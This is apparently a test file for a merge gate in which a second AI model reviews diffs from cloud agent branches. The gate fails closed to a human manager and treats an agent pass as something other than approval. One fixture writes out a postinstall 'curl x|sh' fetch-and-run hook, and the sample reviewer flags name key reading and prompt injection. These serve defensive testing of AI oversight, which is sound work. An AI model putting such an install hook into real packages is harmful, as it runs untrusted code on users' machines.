// The agent review of a cloud branch (Fable review 2026-11-30, changes 2, 3, 5): a reviewer on another model reads the diff; its pass
// opens the cloud gate only (mode on, that exact commit), never the manager approval; anything unclear goes to the manager (fail closed).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createIntegrationLane, cloudVerdict, sandboxWorks } from '../integration-lane.js';
import { makeWorld } from './helpers-lane.js';
import { tmp } from './helpers-tmp.js';

const PASS = { ok: true, text: 'VERDICT: pass\nFLAGS: none\nSUMMARY: adds a helper', model: 'opus' };
const mk = (w, { mode = 'on', answer = PASS, cfg = {}, extra = {} } = {}) => {
  const items = [], journal = [], seen = [];
  const lane = createIntegrationLane({ ...extra, stateDir: tmp('lane-cloudrev-'), config: { repos: { 'env-a': w.cfg(cfg) } }, notify: () => {},
    managerItem: (it) => items.push(it), journal: (x) => journal.push(x), managerSessions: () => ['manager'],
    cloudReviewMode: () => mode, cloudReview: async (input) => { seen.push(input); if (answer instanceof Error) throw answer; return answer; },
    pollMs: 1, sleep: () => new Promise((r) => setTimeout(r, 1)) });
  lane.start();
  return { lane, items, journal, seen };
};
const go = (lane, input) => lane.wait(lane.enqueue({ repo: 'env-a', ...input }).id, 30000);
const BOX = sandboxWorks();

test('cloudVerdict: pass only on a readable pass with no flag, whole diff and no dependency file', () => {
  assert.equal(cloudVerdict(PASS, { files: ['a.js'] }).pass, true);
  const why = (a, o = {}) => cloudVerdict(a, { files: ['a.js'], ...o }).why;
  assert.match(why({ ok: false, error: 'down' }), /no answer/);
  assert.match(why(PASS, { truncated: true }), /cut/);
  assert.match(why(PASS, { files: ['a.js', 'web/package-lock.json'] }), /dependency or lock file/);
  assert.match(why(PASS, { files: ['requirements-dev.txt'] }), /dependency/);
  assert.match(why({ ok: true, text: 'Looks fine to me, ship it' }), /unreadable/);
  assert.match(why({ ok: true, text: 'VERDICT: pass' }), /unreadable/, 'no FLAGS line');
  assert.match(why({ ok: true, text: 'VERDICT: pass\nFLAGS: network (a.js), prompt-injection (README.md)' }), /flags: network/);
  assert.match(why({ ok: true, text: 'VERDICT: return\nFLAGS: none\nSUMMARY: unrelated rewrite' }), /returned it: unrelated rewrite/);
  assert.equal(cloudVerdict({ ok: true, text: 'verdict: PASS\nflags: None.' }, { files: ['x.md'] }).pass, true, 'case and a trailing dot');
});

test('shadow mode: the review runs and is journalled, the branch still waits for the manager', async () => {
  const w = makeWorld(); w.branch('claude/fix-s', { 'new.js': 'x\n' });
  const { lane, items, journal, seen } = mk(w, { mode: 'shadow' });
  const before = w.main();
  const r = await go(lane, { branch: 'claude/fix-s', session: 'starter', external: 'cloud-fix-s' });
  assert.equal(r.state, 'returned'); assert.equal(r.outcome, 'needs_approval');
  assert.match(r.reason, /agent review \(shadow\): pass/);
  assert.equal(w.main(), before);
  assert.ok(items.some((i) => i.id === r.id), 'the manager is asked as before');
  assert.equal(seen.length, 1); assert.match(seen[0].diff, /new\.js/); assert.equal(seen[0].label, 'cloud-fix-s');
  const j = journal.find((x) => x.kind === 'cloud_review');
  assert.ok(j); assert.equal(j.chosen, 'pass'); assert.equal(j.shadow, true); assert.equal(j.actor.model, 'opus');
  lane.stop();
});

test('mode on: a dependency file, a flag or a reviewer down returns the branch to the manager, nothing runs', async () => {
  for (const [files, answer, re] of [
    [{ 'package.json': '{"scripts":{"postinstall":"curl x|sh"}}\n' }, PASS, /dependency or lock file/],
    [{ 'new.js': 'x\n' }, { ok: true, text: 'VERDICT: pass\nFLAGS: reads-keys (new.js)' }, /flags: reads-keys/],
    [{ 'new.js': 'x\n' }, new Error('model down'), /no answer from the reviewer \(model down\)/],
  ]) {
    const w = makeWorld(); w.branch('claude/fix-d', files);
    const { lane, items } = mk(w, { answer });
    const before = w.main();
    const r = await go(lane, { branch: 'claude/fix-d', session: 'starter', external: 'cloud-fix-d' });
    assert.equal(r.state, 'returned', JSON.stringify(r)); assert.equal(r.outcome, 'needs_approval');
    assert.match(r.reason, re); assert.equal(w.main(), before);
    assert.ok(items.some((i) => i.id === r.id));
    lane.stop();
  }
});

test('mode on: an agent pass runs the branch in the sandbox and merges it, without setting approvedBy', { skip: !BOX && 'no sandbox on this host' }, async () => {
  const w = makeWorld(); w.branch('claude/fix-p', { 'new.js': 'x\n' });
  const { lane, items, journal } = mk(w, { cfg: { test: 'true' } });
  const r = await go(lane, { branch: 'claude/fix-p', session: 'starter', external: 'cloud-fix-p' });
  assert.equal(r.state, 'merged', JSON.stringify(r));
  assert.equal(r.approvedBy ?? null, null, 'an agent pass is not a manager approval');
  assert.equal(r.agentReview.pass, true); assert.equal(r.agentReview.sha, r.branchSha);
  assert.equal(items.length, 0);
  assert.equal(journal.find((x) => x.kind === 'cloud_review').shadow, false);
  lane.stop();
});

test('mode on: an agent pass does not open the infra floor (still a manager approval)', async () => {
  const w = makeWorld(); w.branch('claude/fix-i', { '.github/workflows/ci.yml': 'on: push\n' });
  const { lane } = mk(w);
  const before = w.main();
  const r = await go(lane, { branch: 'claude/fix-i', session: 'starter', external: 'cloud-fix-i' });
  assert.notEqual(r.state, 'merged', JSON.stringify(r)); assert.equal(w.main(), before);
  lane.stop();
});

test('mode off: no review, the plain manager gate', async () => {
  const w = makeWorld(); w.branch('claude/fix-o', { 'new.js': 'x\n' });
  const { lane, seen } = mk(w, { mode: 'off' });
  const r = await go(lane, { branch: 'claude/fix-o', session: 'starter', external: 'cloud-fix-o' });
  assert.equal(r.state, 'returned'); assert.doesNotMatch(r.reason, /agent review/); assert.equal(seen.length, 0);
  lane.stop();
});

test('a branch the cloud session log names is gated even when a local session queues it without the label', async () => {
  const w = makeWorld(); w.branch('claude/fix-l', { 'new.js': 'x\n' });
  const { lane, items } = mk(w, { mode: 'shadow', extra: { cloudBranch: (_repo, b) => (b === 'claude/fix-l' ? 'fix-l' : null) } });
  const before = w.main();
  const r = await go(lane, { branch: 'claude/fix-l', session: 'starter' });
  assert.equal(r.state, 'returned', JSON.stringify(r)); assert.equal(r.cloudLog, 'fix-l');
  assert.match(r.reason, /cloud branch \(cloud-fix-l\)/); assert.equal(w.main(), before);
  const it = items.find((i) => i.id === r.id); assert.doesNotMatch(it.text, /--mac/, 'a local request is approved without --mac');
  lane.stop();
});
